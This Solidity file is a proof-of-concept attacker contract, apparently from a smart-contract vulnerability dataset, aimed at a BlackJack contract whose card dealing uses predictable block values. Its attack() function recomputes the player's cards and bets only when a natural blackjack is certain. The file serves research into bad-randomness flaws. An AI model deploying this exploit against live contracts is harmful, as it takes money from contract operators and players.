pragma solidity ^0.4.9;

import "../dataset/bad_randomness/blackjack.sol";

// PoC attacker for the bad_randomness vulnerability in BlackJack.
// Deck.deal() derives "randomness" only from block.number, block.timestamp and
// block.blockhash(block.number) (which is 0 for the current block) plus the
// caller address, so a calling CONTRACT can locally recompute the exact cards it
// will be dealt in the SAME transaction. The attacker only bets when it can
// predict a natural blackjack (guaranteed win), otherwise it reverts, risking
// nothing.
contract BlackjackAttack {
    // NOTE: no "using Deck for *;" here. It would attach the library's
    // deal(address,uint8) to the BlackJack type, making target.deal ambiguous
    // with the contract's own deal() payable function. We call Deck.* explicitly.

    BlackJack public target;
    uint public bet = 50 finney; // == minBet

    function BlackjackAttack(address _t) public payable {
        target = BlackJack(_t);
    }

    // receive winnings from the BlackJack contract
    function () public payable {}

    // Replicates BlackJack.calculateScore's "big" score for the two player cards.
    function scoreBig2(uint8 a, uint8 b) internal returns (uint8) {
        uint8[2] memory arr;
        arr[0] = a;
        arr[1] = b;
        uint8 s = 0;
        bool used = false;
        for (uint i = 0; i < 2; i++) {
            uint8 c = arr[i];
            if (Deck.isAce(c) && !used) {
                s += Deck.valueOf(c, true);
                used = true;
            } else {
                s += Deck.valueOf(c, false);
            }
        }
        return s;
    }

    function attack() public {
        // Predict the two player cards exactly as BlackJack.deal() will deal them
        // (same block context, same player address == address(this)).
        uint8 p0 = Deck.deal(address(this), 0);
        uint8 p1 = Deck.deal(address(this), 2);

        // Only play when a natural blackjack is guaranteed.
        require(scoreBig2(p0, p1) == 21);

        // Now actually place the bet; the contract will pay out 2x or 2.5x.
        target.deal.value(bet)();
    }

    function balance() public view returns (uint) {
        return address(this).balance;
    }
}
